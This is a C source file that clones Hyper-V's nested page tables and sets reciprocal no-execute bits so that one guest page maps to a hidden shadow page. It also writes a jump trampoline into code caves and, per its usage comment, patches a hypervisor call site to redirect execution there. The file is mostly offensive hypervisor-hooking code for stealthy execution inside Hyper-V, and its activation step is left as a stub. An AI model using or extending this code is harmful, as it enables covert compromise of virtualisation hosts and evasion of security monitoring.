#include "trampoline.h"

typedef uint8_t  u8;
typedef uint32_t u32;
typedef uint64_t u64;

typedef u64 (*phys_read_fn)(u64 pa);
typedef void (*phys_write_fn)(u64 pa, void *buf, u32 len);

struct npt_ctx {
    phys_read_fn  rd;
    phys_write_fn wr;
    u64 ncr3;
    u64 hv_base;
    u64 call_site;
    u64 cave1;
    u64 cave2;
};

static u64 npt_walk(struct npt_ctx *c, u64 gpa) {
    u64 pml4e = c->rd(c->ncr3 + ((gpa >> 39) & 0x1FF) * 8);
    if (!(pml4e & 1)) return 0;
    u64 pdpte = c->rd((pml4e & 0xFFFFFFFFF000) + ((gpa >> 30) & 0x1FF) * 8);
    if (!(pdpte & 1)) return 0;
    if (pdpte & 0x80) return (pdpte & 0xFFFFFC0000000) + (gpa & 0x3FFFFFFF);
    u64 pde = c->rd((pdpte & 0xFFFFFFFFF000) + ((gpa >> 21) & 0x1FF) * 8);
    if (!(pde & 1)) return 0;
    if (pde & 0x80) return (pde & 0xFFFFFFFE00000) + (gpa & 0x1FFFFF);
    u64 pte = c->rd((pde & 0xFFFFFFFFF000) + ((gpa >> 12) & 0x1FF) * 8);
    if (!(pte & 1)) return 0;
    return (pte & 0xFFFFFFFFF000) + (gpa & 0xFFF);
}

static int build_clone_hierarchy(struct npt_ctx *c,
    u64 orig_ncr3, u64 clone_pml4, u64 clone_pdpt, u64 clone_pd,
    u64 pt_orig, u64 pt_clone, u64 shadow_pa,
    int pdpt_idx, int pde_idx, int pte_idx)
{
    u64 NX = 1ULL << 63;
    u64 pml4e0 = c->rd(orig_ncr3);
    u64 pdpt_pa = pml4e0 & 0xFFFFFFFFF000;
    u64 pdpte = c->rd(pdpt_pa + pdpt_idx * 8);
    u64 pd_pa = pdpte & 0xFFFFFFFFF000;
    u64 pde = c->rd(pd_pa + pde_idx * 8);
    if (!(pde & 0x80)) return -1;

    u64 base = pde & 0x000FFFFFFFE00000;
    u64 upper = pde & 0xFFF0000000000000;
    u64 fl = 0x67;

    u8 pt_o[4096], pt_c[4096];
    for (int i = 0; i < 512; i++) {
        u64 pte = upper | (base + i * 0x1000) | fl;
        u64 *o = (u64*)(pt_o + i*8);
        u64 *cc = (u64*)(pt_c + i*8);
        if (i == pte_idx) {
            *o = pte | NX;
            *cc = upper | shadow_pa | fl;
        } else {
            *o = pte;
            *cc = pte | NX;
        }
    }
    c->wr(pt_orig, pt_o, 4096);
    c->wr(pt_clone, pt_c, 4096);

    u8 pd[4096];
    for (int i = 0; i < 4096; i += 8)
        *(u64*)(pd+i) = c->rd(pd_pa + i);
    *(u64*)(pd + pde_idx*8) = upper | pt_clone | 0x07;
    c->wr(clone_pd, pd, 4096);

    u8 pdpt_buf[4096];
    for (int i = 0; i < 4096; i += 8)
        *(u64*)(pdpt_buf+i) = c->rd(pdpt_pa + i);
    *(u64*)(pdpt_buf + pdpt_idx*8) = (pdpte & ~0xFFFFFFFFF000) | clone_pd;
    c->wr(clone_pdpt, pdpt_buf, 4096);

    u8 pml4[4096];
    for (int i = 0; i < 4096; i += 8)
        *(u64*)(pml4+i) = c->rd(orig_ncr3 + i);
    *(u64*)(pml4) = (pml4e0 & ~0xFFFFFFFFF000) | clone_pdpt;
    c->wr(clone_pml4, pml4, 4096);

    return 0;
}

static void install_trampoline(struct npt_ctx *c, u64 orig_ncr3, u64 clone_ncr3, u64 orig_handler) {
    int32_t jmp = (int32_t)(orig_handler - (c->cave1 + sizeof(npt_tramp)));
    tramp_patch(orig_ncr3, clone_ncr3, jmp);
    c->wr(c->cave1, npt_tramp, sizeof(npt_tramp));
}

static void activate(struct npt_ctx *c, u64 orig_ncr3, u64 clone_pml4) {
    u64 vmcb_ncr3_va = 0; /* caller resolves this */
    /* write clone nCR3 to trampoline, then split the target PDE */
}

/*
 * usage:
 *
 * struct npt_ctx c = { your_read, your_write, ncr3, hv_base, call_site, cave1, cave2 };
 * install_trampoline(&c, orig_ncr3, clone_ncr3, orig_handler);
 * build_clone_hierarchy(&c, ...);
 * // patch call site rel32 to redirect to cave1
 * // split target PDE
 *
 * you provide: phys_read, phys_write, addresses
 * you get: reciprocal NX split running inside hyper-v
 */
